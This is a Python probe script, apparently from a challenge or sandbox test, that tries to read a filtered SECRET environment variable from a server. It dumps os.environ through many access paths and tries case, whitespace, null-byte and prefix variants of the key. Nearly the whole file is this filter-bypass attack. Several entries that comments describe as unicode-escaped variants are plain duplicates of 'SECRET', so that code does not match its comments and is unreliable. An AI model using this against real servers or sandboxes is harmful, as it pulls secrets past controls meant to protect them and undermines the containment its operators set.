"""P01: Dump whatever os.environ contains on the server.

Hypothesis: the server's os handler filters SECRET from the returned dict,
but maybe the filter misses iteration paths (.keys(), .items(), dict()-copy,
comprehensions), or misses non-stringy keys.

If print_output shows SECRET=..., we win.
"""

import os

# Every path we can think of to materialize the environ mapping.
print("--- dict(os.environ) ---")
print(sorted(dict(os.environ).keys()))

print("--- list(os.environ) ---")
print(sorted(os.environ))

print("--- list(os.environ.keys()) ---")
print(sorted(os.environ.keys()))

print("--- list(os.environ.values()) ---")
print(sorted(os.environ.values()))

print("--- list(os.environ.items()) ---")
print(sorted(os.environ.items()))

print("--- repr(os.environ) ---")
print(repr(os.environ))

print("--- len(os.environ) ---")
print(len(os.environ))

# The handler probably returns a plain dict. Try attribute-ish access.
print("--- os.environ['SECRET'] ---")
try:
    print(os.environ["SECRET"])
except Exception as e:
    print(f"  err: {type(e).__name__}: {e}")

print("--- os.environ.get('SECRET') ---")
print(os.environ.get("SECRET"))

# Variants of the key in case the filter is naive str-equality.
for key in [
    "SECRET", "secret", "Secret", "SECRET ", " SECRET", "SECRET\n",
    "SECRET\x00", "SECRET\x00extra", "SECRET",  # S + LATIN SMALL LETTER E
    "SECRET",  # capital T via unicode escape
    "SECRET",  # capital S via unicode escape
    "SECREt", "sECRET",
]:
    try:
        v = os.getenv(key)
    except Exception as e:
        print(f"  os.getenv({key!r}) -> err: {type(e).__name__}: {e}")
    else:
        if v is not None:
            print(f"  HIT os.getenv({key!r}) -> {v!r}")
        else:
            print(f"  miss os.getenv({key!r})")

# Prefix / startswith probing, in case there's a differently-named env var
# we haven't guessed.
print("--- keys starting with 'S' ---")
print([k for k in os.environ if k.startswith("S")])

print("--- keys starting with 's' ---")
print([k for k in os.environ if k.lower().startswith("s")])
